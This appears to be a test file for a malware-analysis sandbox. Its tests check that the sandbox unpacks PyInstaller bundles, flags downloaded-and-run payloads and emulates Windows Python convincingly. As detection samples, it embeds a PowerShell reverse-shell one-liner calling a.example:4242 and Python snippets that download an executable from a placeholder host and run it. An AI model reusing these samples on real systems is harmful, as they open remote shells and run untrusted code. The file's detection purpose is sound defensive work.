  const code = inflated(OLD_CODE[12]), name = (text) => Buffer.from(`${text}\0`), be = (...numbers) => { const made = Buffer.alloc(numbers.length * 4); numbers.forEach((n, i) => made.writeUInt32BE(n, i * 4)); return made; };
  const packed = deflateSync(code), number = (n) => { const made = Buffer.alloc(5); made[0] = 0x69; made.writeInt32LE(n, 1); return made; };
  const list = Buffer.concat([Buffer.from([0x5b, 1, 0, 0, 0, 0x29, 2, 0x7a, 5]), Buffer.from("notes"), Buffer.from([0x29, 3]), number(0), number(12), number(packed.length)]);
  const pack = Buffer.concat([Buffer.from("PYZ\0"), be(0, 12 + packed.length), packed, list]);
  const parts = [["s", "main", code], ["z", "PYZ-00.pyz", pack], ["x", "data\\list.txt", Buffer.from("one")]];
  let at = 0;
  const table = Buffer.concat(parts.map(([kind, title, data]) => { const row = Buffer.concat([be(18 + title.length + 1, at, data.length, data.length), Buffer.from([0]), Buffer.from(kind), name(title)]); at += data.length; return row; }));
  const body = Buffer.concat(parts.map(([, , data]) => data));
  const end = Buffer.concat([Buffer.from([0x4d, 0x45, 0x49, 0x0c, 0x0b, 0x0a, 0x0b, 0x0e]), be(body.length + table.length + 88, body.length, table.length, 312), Buffer.concat([Buffer.from("python312.dll"), Buffer.alloc(64)], 64)]);
  const found = await unpackPyInstaller(new Uint8Array(Buffer.concat([body, table, end])));
  assert.deepEqual(found.files.map((f) => f.name), ["main.pyc"]);
  assert.deepEqual(found.parts.map((f) => f.name), ["data/list.txt", "notes.pyc"]);
  assert.equal(found.locked, 0);
  const result = await runInFakePc("main.pyc", found.files[0].bytes, { place: "tool.exe", files: found.parts.map((f) => ({ name: `C:\\Users\\demo\\AppData\\Local\\Temp\\_MEI41202\\${f.name.replace("/", "\\")}`, bytes: f.bytes })) });
  assert.match(result.output, /old python/, result.error);
});

test("an install script that starts the file it downloads is a warning, fetching a library is not", () => {
  const script = (end) => `from setuptools import setup\nimport requests, subprocess\ndef go(u):\n    p = "tool"\n    with open(p, "wb") as h:\n        h.write(requests.get(u).content)\n    ${end}\nsetup(name="a")`;
  assert.equal(judgeSetupScript(script("subprocess.Popen([p])")).length, 1);
  assert.equal(judgeSetupScript(script("subprocess.run(['cmake', '--build', '.'])")).length, 0);
  assert.equal(judgeSetupScript(script("# subprocess.Popen([p])")).length, 0);
});

test("a script that runs whatever a connection sends is a warning, one that only checks a port is not", async () => {
  const shell = `$c = New-Object System.Net.Sockets.TCPClient("a.example",4242);$s = $c.GetStream();$b = New-Object byte[] 1024;while(($i = $s.Read($b, 0, 1024)) -ne 0){$d = "x";$o = (iex $d | Out-String);$s.Write($o,0,1)}`;
  const check = `$c = New-Object System.Net.Sockets.TCPClient("a.example",80);$s = $c.GetStream();$s.Write($b,0,1);$n = $s.Read($b,0,10);$c.Connected`;
  const found = async (code) => (await analyze("a.ps1", new TextEncoder().encode(code))).findings.some((f) => f.id === "socket-commands");
  assert.equal(await found(shell), true);
  assert.equal(await found(check), false);
});

test("functions that a script never calls are tried, ordinary helpers stay harmless", async () => {
  const loads = await run("a.py", `import urllib.request, subprocess, os\ndef fetch(host):\n    p = os.path.join(os.environ["TEMP"], "helper.exe")\n    urllib.request.urlretrieve(f"http://{host}/helper.exe", p)\n    subprocess.run([p])\n`);
  assert.equal(loads.verdict, "suspicious", loads.error);
  const helper = await run("a.py", `import json, os, urllib.request\ndef load(url):\n    with urllib.request.urlopen(url) as r: return json.load(r)\ndef save(name, data):\n    with open(name, "w") as h: json.dump(data, h)\ndef total(items): return sum(items)\n`);
  assert.equal(helper.verdict, "nothing", JSON.stringify(helper.events));
  assert.equal(helper.ended, "finished", helper.error);
});

test("code after python -c is run and judged, and is not called hidden when it can be read in the file", async () => {
  const result = await run("a.py", `import subprocess, sys\nsubprocess.run([sys.executable, "-c", "import urllib.request, os; p = os.path.join(os.environ['TEMP'], 'a.exe'); urllib.request.urlretrieve('http://files.example/a.exe', p); os.startfile(p)"])`);
  assert.equal(result.verdict, "suspicious", result.error);
  assert.ok(result.events.some((e) => e.kind === "remote-code"));
  assert.ok(!result.events.some((e) => e.kind === "hidden-code"));
  const plain = await run("a.py", `import subprocess\nprint(subprocess.run(["python", "-c", "print(1 + 1)"], capture_output=True, text=True).stdout)`);
  assert.equal(plain.verdict, "nothing");
  assert.match(plain.output, /2/);
});

test("replaced functions and libraries look like the real ones", async () => {
  const result = await run("a.py", `import os, traceback, urllib3, chardet, charset_normalizer\nprint(eval.__name__, exec.__name__, open.__name__, type(eval).__name__, eval.__module__)\nprint(repr(eval), repr(os.listdir))\nprint(urllib3.__version__ > "1.21", chardet.__version__ != "1.0.0", charset_normalizer.__version__ != "1.0.0")\ntry: exec("1/0")\nexcept ZeroDivisionError: print("isthisarat" in traceback.format_exc().lower(), "_fake" in traceback.format_exc())`);
  assert.equal(result.output.trim().replaceAll("\r", ""), "eval exec open builtin_function_or_method builtins\n<built-in function eval> <built-in function listdir>\nTrue True True\nFalse False", result.error);
});

test("a program that calls eval once for every letter gets through", async () => {
  const result = await run("a.py", `a, b = "k" * 30000, "m"\nprint(len("".join([eval("chr(ord(a[i]) ^ ord(b[0]))") for i in range(len(a))])))\ny = 5\nprint([eval("y + i") for i in range(3)])`);
  assert.match(result.output, /30000\s+\[5, 6, 7\]/, result.error);
});

test("the parts of the Python world do not overwrite each other's helpers", async () => {
  const names = new Map(), read = (name) => readFileSync(new URL(`../sandbox/${name}.js`, import.meta.url), "utf8");
  for (const part of ["python-world", "python-packages", "python-bytecode"]) for (const [, name] of read(part).matchAll(/^(?:async )?def (\w+)\(/gm)) names.set(name, [...(names.get(name) ?? []), part]);
  assert.deepEqual([...names].filter(([, parts]) => parts.length > 1), []);
  const bound = ["python-world", "python-packages", "python-bytecode"].flatMap((part) => [...read(part).matchAll(/^(?:for (.+?) in |((?:\w+, *)*\w+) = |(?:import|from) (.+))/gm)].flatMap((m) => m[3] ? [...m[3].matchAll(/ as (\w+)/g)].map((x) => x[1]) : (m[1] ?? m[2]).match(/\w+/g)));
  assert.deepEqual(bound.filter((name) => names.has(name)), []);
});

test("programs started through ctypes or in place of the script are seen", async () => {
  const result = await run("a.py", `import ctypes, os, sys\nctypes.windll.shell32.ShellExecuteW(None, "open", "notepad.exe", "a.txt", None, 1)\nctypes.windll.kernel32.WinExec(b"calc.exe", 0)\ntry: os.symlink("a", "b")\nexcept OSError as error: print(error.winerror, OSError().winerror)\nos.execv(sys.executable, [sys.executable, "-c", "print('second')"])`);
  const started = result.events.filter((e) => e.kind === "process").map((e) => e.detail).join("\n");
  assert.match(started, /notepad\.exe a\.txt[\s\S]*calc\.exe/);
  assert.match(result.output, /1314 None\s+second/, result.error);
});

test("ctypes reads and writes GUIDs like Windows", async () => {
  const result = await run("a.py", `import ctypes\nfrom ctypes import byref\ng, p, ole = (ctypes.c_ubyte * 16)(), ctypes.c_wchar_p(), ctypes.windll.ole32\nprint(ole.CLSIDFromString("{00020400-0000-0000-C000-000000000046}", byref(g)), list(g)[:4])\nole.StringFromCLSID(byref(g), byref(p))\nprint(p.value, ole.CLSIDFromString("no", byref(g)) != 0)`);
  assert.match(result.output, /0 \[0, 4, 2, 0\]\s+\{00020400-0000-0000-C000-000000000046\} True/, result.error);
});

test("libraries have a place on the disk, and the script's folder is searched first", async () => {
  const result = await run("a.py", `import sys, requests, pluggy, winreg\nprint(requests.__file__.endswith("site-packages\\\\requests\\\\__init__.py"), "pluggy" in pluggy.__file__, hasattr(winreg, "__file__"), sys.path[0] == __file__.rpartition("\\\\")[0])`);
  assert.match(result.output, /True True False True/, result.error);
});

test("a command that creates a file does not stop the program", async () => {
  const result = await run("a.py", `import os, subprocess\nopen("C:/a.txt", "w").write("x")\nprint(os.system('copy "C:\\\\a.txt" "C:\\\\b.txt"'), open("C:/b.txt").read(), subprocess.run("echo hi> C:\\\\c.txt", shell=True).returncode, open("C:/c.txt").read().strip())`);
  assert.match(result.output, /0 x 0 hi/, result.error);
});
